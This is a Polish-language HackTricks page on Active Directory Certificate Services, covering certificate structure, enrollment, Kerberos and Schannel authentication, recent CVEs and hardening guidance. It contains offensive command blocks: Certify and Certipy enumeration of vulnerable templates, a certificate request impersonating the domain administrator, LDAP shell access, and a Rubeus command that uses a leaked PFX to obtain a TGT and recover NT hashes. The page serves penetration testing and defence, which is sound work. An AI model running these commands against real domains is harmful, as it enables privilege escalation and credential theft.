# <span class="translation-source-anchor" id="ad-certificates"></span>Certyfikaty AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Wprowadzenie

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Elementy certyfikatu

- **Podmiot** certyfikatu wskazuje jego właściciela.
- **Klucz publiczny** jest powiązany z kluczem prywatnym, aby połączyć certyfikat z jego prawowitym właścicielem.
- **Okres ważności**, określony datami **NotBefore** i **NotAfter** , wyznacza czas, przez jaki certyfikat jest ważny.
- Unikatowy **numer seryjny**, nadawany przez urząd certyfikacji (CA), identyfikuje każdy certyfikat.
- **Wystawca** oznacza urząd certyfikacji (CA), który wystawił certyfikat.
- **SubjectAlternativeName** umożliwia przypisanie podmiotowi dodatkowych nazw, zwiększając elastyczność identyfikacji.
- **Ograniczenia podstawowe** określają, czy certyfikat jest przeznaczony dla urzędu certyfikacji (CA), czy podmiotu końcowego, oraz definiują ograniczenia jego użycia.
- **Rozszerzone zastosowania klucza (EKU)** określają za pomocą identyfikatorów obiektów (OID) konkretne przeznaczenie certyfikatu, takie jak podpisywanie kodu lub szyfrowanie poczty e-mail.
- **Algorytm podpisu** określa metodę podpisywania certyfikatu.
- **Podpis**, utworzony przy użyciu klucza prywatnego wystawcy, gwarantuje autentyczność certyfikatu.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Szczególne kwestie

- **Alternatywne nazwy podmiotu (SAN)** rozszerzają zakres zastosowania certyfikatu na wiele tożsamości, co ma kluczowe znaczenie w przypadku serwerów obsługujących wiele domen. Bezpieczne procedury wystawiania certyfikatów są niezbędne, aby zapobiec ryzyku podszywania się przez atakujących manipulujących specyfikacją SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Urzędy certyfikacji (CA) w usłudze Active Directory (AD)

AD CS rozpoznaje certyfikaty CA w lesie AD za pośrednictwem wyznaczonych kontenerów, z których każdy pełni odrębną funkcję:<sup>[[4]](#references)</sup>

- Kontener **Certification Authorities** przechowuje zaufane certyfikaty głównych urzędów certyfikacji.
- Kontener **Enrolment Services** zawiera informacje o firmowych urzędach certyfikacji i ich szablonach certyfikatów.
- Obiekt **NTAuthCertificates** zawiera certyfikaty CA zatwierdzone do uwierzytelniania w AD.
- Kontener **AIA (Authority Information Access)** ułatwia weryfikację łańcucha certyfikatów, udostępniając certyfikaty pośrednie i certyfikaty urzędów certyfikacji powiązanych.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Uzyskiwanie certyfikatu: przebieg żądania certyfikatu klienta

1. Proces żądania rozpoczyna się od wyszukania przez klientów firmowego urzędu certyfikacji.
2. Po wygenerowaniu pary kluczy publicznego i prywatnego tworzony jest CSR zawierający klucz publiczny i inne informacje.
3. CA ocenia CSR pod kątem dostępnych szablonów certyfikatów i wystawia certyfikat zgodnie z uprawnieniami określonymi w szablonie.
4. Po zatwierdzeniu CA podpisuje certyfikat swoim kluczem prywatnym i zwraca go klientowi.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Szablony certyfikatów

Zdefiniowane w AD szablony te określają ustawienia i uprawnienia dotyczące wystawiania certyfikatów, w tym dozwolone EKU oraz prawa do rejestrowania lub modyfikowania. Mają kluczowe znaczenie dla zarządzania dostępem do usług certyfikatów.<sup>[[4]](#references)</sup>

**Wersja schematu szablonu ma znaczenie.** Starsze szablony **v1** (na przykład wbudowany szablon **WebServer** ) nie mają kilku nowoczesnych mechanizmów wymuszania ograniczeń. Badania nad **ESC15/EKUwu** wykazały, że w przypadku **szablonów v1** żądający może umieścić w CSR **zasady aplikacji/EKU** , które są **preferowane względem** EKU skonfigurowanych w szablonie, co umożliwia uzyskanie certyfikatów uwierzytelniania klienta, agenta rejestracji, lub podpisywania kodu, mając jedynie prawa do rejestrowania. Preferuj **szablony v2/v3**, usuwaj lub zastępuj domyślne szablony v1 i ściśle ograniczaj EKU do zamierzonego zastosowania.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Rejestrowanie certyfikatów

Proces rejestrowania certyfikatów rozpoczyna administrator, który **tworzy szablon certyfikatu**, a następnie **publikuje** go urząd certyfikacji przedsiębiorstwa (CA). Dzięki temu szablon jest dostępny dla klientów do rejestrowania certyfikatów. Osiąga się to przez dodanie nazwy szablonu do pola `certificatetemplates` obiektu Active Directory.<sup>[[4]](#references)</sup>

Aby klient mógł zażądać certyfikatu, należy przyznać mu **uprawnienia do rejestrowania** . Uprawnienia te są określane przez deskryptory zabezpieczeń samego szablonu certyfikatu oraz urzędu CA przedsiębiorstwa. Aby żądanie zakończyło się powodzeniem, uprawnienia muszą być przyznane w obu tych miejscach.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Uprawnienia do rejestrowania w szablonie

Uprawnienia te są określane za pomocą wpisów kontroli dostępu (ACE), które definiują między innymi takie uprawnienia:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** i **Certificate-AutoEnrollment** — uprawnienia powiązane z określonymi identyfikatorami GUID.
- **ExtendedRights** — przyznaje wszystkie uprawnienia rozszerzone.
- **FullControl/GenericAll** — zapewnia pełną kontrolę nad szablonem.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Uprawnienia do rejestrowania w urzędzie CA przedsiębiorstwa

Uprawnienia urzędu CA są określone w jego deskryptorze zabezpieczeń, dostępnym w konsoli zarządzania urzędem certyfikacji. Niektóre ustawienia umożliwiają nawet użytkownikom z ograniczonymi uprawnieniami zdalny dostęp, co może stanowić zagrożenie dla bezpieczeństwa.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Dodatkowe mechanizmy kontroli wystawiania

Mogą mieć zastosowanie określone mechanizmy kontroli, takie jak:<sup>[[4]](#references)</sup>

- **Zatwierdzenie przez kierownika**: Żądania pozostają w stanie oczekiwania do czasu zatwierdzenia przez kierownika ds. certyfikatów.
- **Agenci rejestracji i wymagane podpisy**: Określają liczbę podpisów wymaganych w CSR oraz wymagane identyfikatory OID zasad aplikacji.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Metody żądania certyfikatów

Certyfikaty można uzyskać za pośrednictwem:<sup>[[4]](#references)</sup>

1. **Protokół rejestracji certyfikatów klienta systemu Windows** (MS-WCCE) za pomocą interfejsów DCOM.
2. **Zdalny protokół ICertPassage** (MS-ICPR) za pośrednictwem nazwanych potoków lub TCP/IP.
3. **internetowy interfejs rejestracji certyfikatów** z zainstalowaną rolą Rejestracja w sieci Web urzędu certyfikacji.
4. **Usługa rejestracji certyfikatów** (CES) w połączeniu z usługą zasad rejestracji certyfikatów (CEP).
5. **Usługa rejestracji urządzeń sieciowych** (NDES) dla urządzeń sieciowych, korzystająca z prostego protokołu rejestracji certyfikatów (SCEP).

Użytkownicy systemu Windows mogą również zażądać certyfikatów za pomocą interfejsu graficznego (`certmgr.msc` lub `certlm.msc`) albo narzędzi wiersza poleceń (`certreq.exe` lub polecenia PowerShell `Get-Certificate`).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Uwierzytelnianie certyfikatem

Usługa Active Directory (AD) obsługuje uwierzytelnianie certyfikatem, wykorzystując głównie protokoły **Kerberos** i **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Proces uwierzytelniania Kerberos

W procesie uwierzytelniania Kerberos żądanie użytkownika dotyczące biletu przyznającego bilety (TGT) jest podpisywane przy użyciu **klucza prywatnego** certyfikatu użytkownika. Kontroler domeny przeprowadza kilka walidacji tego żądania, w tym sprawdza **ważność**, **ścieżkę** i **stan unieważnienia** certyfikatu. Walidacja obejmuje również sprawdzenie, czy certyfikat pochodzi z zaufanego źródła, oraz potwierdzenie, że wystawca znajduje się w **magazynie certyfikatów NTAUTH**. Pomyślna walidacja skutkuje wydaniem biletu TGT. Obiekt **`NTAuthCertificates`** w usłudze AD, znajdujący się pod adresem:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

ma kluczowe znaczenie dla ustanowienia zaufania na potrzeby uwierzytelniania certyfikatem.<sup>[[4]](#references)</sup>

Od czasu wdrożenia **KB5014754** współczesne uwierzytelnianie Kerberos certyfikatem dotyczy głównie **siły mapowania**, a nie tylko EKU.<sup>[[2]](#references)</sup> W środowiskach o zaostrzonych zabezpieczeniach:

- Certyfikat zawierający wyłącznie **UPN/DNS SAN** może już nie wystarczać do logowania.
- KDC preferuje **silne powiązanie**, zazwyczaj **rozszerzenie zabezpieczeń SID** (`1.3.6.1.4.1.311.25.2`) albo silne jawne mapowanie w `altSecurityIdentities`.
- Jeśli certyfikat nie ma silnego mapowania, kontrolery domeny rejestrują zdarzenie **Kdcsvc o identyfikatorze 39/41** w trybie zgodności i odmawiają uwierzytelnienia w trybie wymuszania.
- W mieszanych ścieżkach ataku **ESC9/ESC16** mają znaczenie, ponieważ usuwają rozszerzenie SID z wydanych certyfikatów; operatorzy polegają wtedy na jawnych mapowaniach lub formatach SID w adresie URL SAN, jeśli dana ścieżka ataku je obsługuje.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Uwierzytelnianie Secure Channel (Schannel)

Schannel umożliwia bezpieczne połączenia TLS/SSL, w których podczas uzgadniania klient przedstawia certyfikat, który — jeśli zostanie pomyślnie zweryfikowany — umożliwia dostęp.<sup>[[5]](#references)</sup> Mapowanie certyfikatu na konto AD może obejmować funkcję **S4U2Self** protokołu Kerberos lub **alternatywną nazwę podmiotu (SAN)** certyfikatu, a także inne metody.<sup>[[4]](#references)</sup>

Schannel jest również praktycznym rozwiązaniem zastępczym, gdy **PKINIT** jest niedostępny. Na przykład, jeśli kontroler domeny nie ma odpowiedniego certyfikatu **Smart Card Logon** , narzędzia `certipy auth`/PKINIT mogą nie uzyskać biletu TGT, ale ten sam certyfikat nadal może być użyteczny do uwierzytelniania i wykonywania operacji LDAP przez **LDAPS** lub **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Wyliczanie usług certyfikatów AD

Usługi certyfikatów AD można wyliczać za pomocą zapytań LDAP, ujawniając informacje o **korporacyjnych urzędach certyfikacji (CA)** i ich konfiguracji. Jest to dostępne dla każdego użytkownika uwierzytelnionego w domenie, bez specjalnych uprawnień.<sup>[[4]](#references)</sup> Narzędzia takie jak **[Certify](https://github.com/GhostPack/Certify)** i **[Certipy](https://github.com/ly4k/Certipy)** służą do wyliczania i oceny podatności w środowiskach AD CS.<sup>[[6]](#references)</sup>

Polecenia służące do korzystania z tych narzędzi obejmują:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Flagi wyliczania Certify i PKINIT za pomocą Rubeus

Poniższe warianty polecenia Certify zachowują swoje odrębne filtry i opcje wyjściowe.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus może również użyć certyfikatu PFX chronionego hasłem do uwierzytelniania PKINIT i zażądać biletu TGT. Opcjonalny przełącznik `/getcredentials` żąda biletu usługi U2U i podejmuje próbę odzyskania skrótu NT konta:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Informacje o nadużyciach szablonów i urzędów certyfikacji specyficznych dla ESC można znaleźć w sekcji [Eskalacja uprawnień w domenie AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Najnowsze luki w zabezpieczeniach i aktualizacje (2022–2025)

| Rok | ID / Nazwa | Wpływ | Najważniejsze wnioski |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – „Certifried” / ESC6 | *Eskalacja uprawnień* przez podszywanie się pod certyfikaty kont komputerów podczas PKINIT. | Poprawka została uwzględniona w aktualizacjach zabezpieczeń z **10 maja 2022 r.** Mechanizmy audytu i silnego mapowania wprowadzono za pośrednictwem **KB5014754**; środowiska powinny obecnie działać w trybie *pełnego wymuszania* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Zdalne wykonywanie kodu* w rolach AD CS Web Enrollment (certsrv) i CES. | Publicznie dostępne PoC są ograniczone, ale podatne składniki IIS są często wystawione wewnątrz sieci. Poprawkę udostępniono w ramach aktualizacji Patch Tuesday z **lipca 2023 r.** .  |
| 2024 | **CVE-2024-49019** – „EKUwu” / ESC15 | W przypadku **szablonów v1** osoba żądająca, która ma uprawnienia do rejestrowania, może umieścić w CSR **zasady aplikacji/EKU** , które mają pierwszeństwo przed EKU szablonu, uzyskując certyfikaty do uwierzytelniania klienta, pełnienia roli agenta rejestracji lub podpisywania kodu. | Poprawkę udostępniono **12 listopada 2024 r.** Zastąp szablony v1 (np. domyślny WebServer) lub wprowadź ich nowsze wersje, ogranicz EKU do zamierzonego zastosowania i ogranicz uprawnienia do rejestrowania. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Harmonogram wzmacniania zabezpieczeń Microsoft (KB5014754)

Microsoft wprowadził wdrożenie w trzech fazach (Zgodność → Audyt → Wymuszanie), aby odejść od słabych, niejawnych mapowań uwierzytelniania certyfikatami Kerberos. Od **11 lutego 2025 r.** kontrolery domeny automatycznie przełączają się w tryb **Pełnego wymuszania** , jeśli wartość rejestru `StrongCertificateBindingEnforcement` nie jest ustawiona. Microsoft później zaktualizował harmonogram, tak aby powrót do trybu zgodności był możliwy do aktualizacji zabezpieczeń z **9 września 2025 r.** <sup>[[2]](#references)</sup> Administratorzy powinni:

1. Zainstalować aktualizacje na wszystkich kontrolerach domeny i serwerach AD CS (z maja 2022 r. lub nowsze).
2. Monitorować zdarzenia o identyfikatorze 39/41 w poszukiwaniu słabych mapowań podczas fazy *audytu* .
3. Ponownie wystawić certyfikaty uwierzytelniania klientów z nowym **rozszerzeniem SID** lub skonfigurować silne mapowania ręczne, zanim wymuszanie zablokuje słabe mapowania.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Uwagi dla operatorów dotyczące wzmocnionych lasów

- **W środowiskach z 2025 r. i nowszych ESC1/ESC6 to już nie cała historia** . Jeśli występujesz o certyfikat dla innego podmiotu, zwykle potrzebujesz również artefaktu silnego mapowania, takiego jak rozszerzenie SID lub jawne mapowanie.
- **ESC15 (EKUwu)** ma największą wartość głównie w niezałatanych środowiskach, ponieważ pozwala przekształcić nieszkodliwe szablony **v1** , takie jak **WebServer** , w certyfikaty umożliwiające uwierzytelnianie lub działanie jako agent rejestracji przez wstrzyknięcie **zasad aplikacji**. Kerberos PKINIT nadal ocenia EKU, ale **LDAP Schannel** uwzględnia również zasady aplikacji, przez co nadużycia oparte na LDAP pozostają istotne.<sup>[[1]](#references)</sup>
- **ESC16** to ustawienie obejmujące cały urząd certyfikacji: jeśli urząd certyfikacji globalnie wyłączy rozszerzenie zabezpieczeń SID, każdy wystawiony certyfikat będzie podlegał słabszemu mapowaniu, chyba że łańcuch ataku wstrzyknie SID w innym obsługiwanym formacie.
- **Uprawnienia ESC7 są odrębne:** nadanie uprawnienia `ManageCA` może umożliwić zmianę ustawień, takich jak `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), natomiast `ManageCertificates` dotyczy zatwierdzania żądań. Jawne odmówienie uprawnień do zarządzania certyfikatami może zablokować tę ścieżkę zatwierdzania, nawet jeśli przyznano również uprawnienie Allow; przed łączeniem ustawień i szablonów należy ocenić efektywną listę ACL urzędu certyfikacji. Zobacz [ocenę listy ACL urzędu certyfikacji firmy Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Udoskonalenia wykrywania i wzmacniania zabezpieczeń

* **Czujnik AD CS usługi Defender for Identity (2023–2024)** udostępnia teraz oceny stanu zabezpieczeń dla ESC1–ESC8/ESC11 i generuje alerty w czasie rzeczywistym, takie jak *„Wystawienie certyfikatu kontrolera domeny dla podmiotu innego niż kontroler domeny”* (ESC8) oraz *„Zapobiegaj rejestrowaniu certyfikatów z dowolnymi zasadami aplikacji”* (ESC15). Aby korzystać z tych funkcji wykrywania, należy wdrożyć czujniki na wszystkich serwerach AD CS.<sup>[[3]](#references)</sup>
* Wyłącz opcję **„Podaj w żądaniu”** we wszystkich szablonach lub ściśle ogranicz jej użycie; preferuj jawnie określone wartości SAN/EKU.
* Usuń z szablonów **Dowolny cel** lub **Brak EKU** , chyba że są bezwzględnie wymagane (ogranicza scenariusze ESC2).
* W przypadku wrażliwych szablonów (np. WebServer / CodeSigning) wymagaj **zatwierdzenia przez kierownika** lub stosuj dedykowane procesy agenta rejestracji.
* Ogranicz rejestrację przez sieć Web (`certsrv`) oraz punkty końcowe CES/NDES do zaufanych sieci lub zabezpiecz je uwierzytelnianiem za pomocą certyfikatu klienta.
* Wymuś szyfrowanie rejestracji RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) w celu ograniczenia ryzyka ESC11 (przekaźnik RPC). Ta flaga jest **domyślnie włączona**, ale często wyłącza się ją na potrzeby starszych klientów, co ponownie otwiera drogę do ataków przekaźnikowych.
* Zabezpiecz **punkty końcowe rejestracji oparte na IIS** (CES/Certsrv): wyłącz NTLM, jeśli to możliwe, lub wymagaj HTTPS + Extended Protection, aby blokować ataki przekaźnikowe ESC8.

Oceń ESC11 na hoście z urzędem certyfikacji (CA), który może być serwerem członkowskim domeny, a nie kontrolerem domeny. Odczytaj `InterfaceFlags` aktywnego urzędu CA w kluczu `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; nieczytelna lub brakująca wartość oznacza nieznany wynik, a nie dowód na to, że szyfrowanie RPC jest wyłączone. Nieustawiony bit `IF_ENFORCEENCRYPTICERTREQUEST` wskazuje na konfigurację wymagającą dalszej weryfikacji: potrzebny jest osiągalny punkt końcowy rejestracji RPC, możliwe do wymuszenia poświadczenia oraz użyteczny szablon certyfikatu. W przypadku ESC8 samo wyzwanie NTLM przez HTTP nie wystarczy: potwierdź, że istnieje działający punkt końcowy rejestracji.

---

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [EKUwu: nie kolejny przypadek ESC w AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Zmiany uwierzytelniania opartego na certyfikatach na kontrolerach domeny Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Oceny stanu zabezpieczeń certyfikatów — Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: nadużywanie usług certyfikatów Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Uwierzytelnianie klientów SSL/TLS — czym jest i jak działa?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
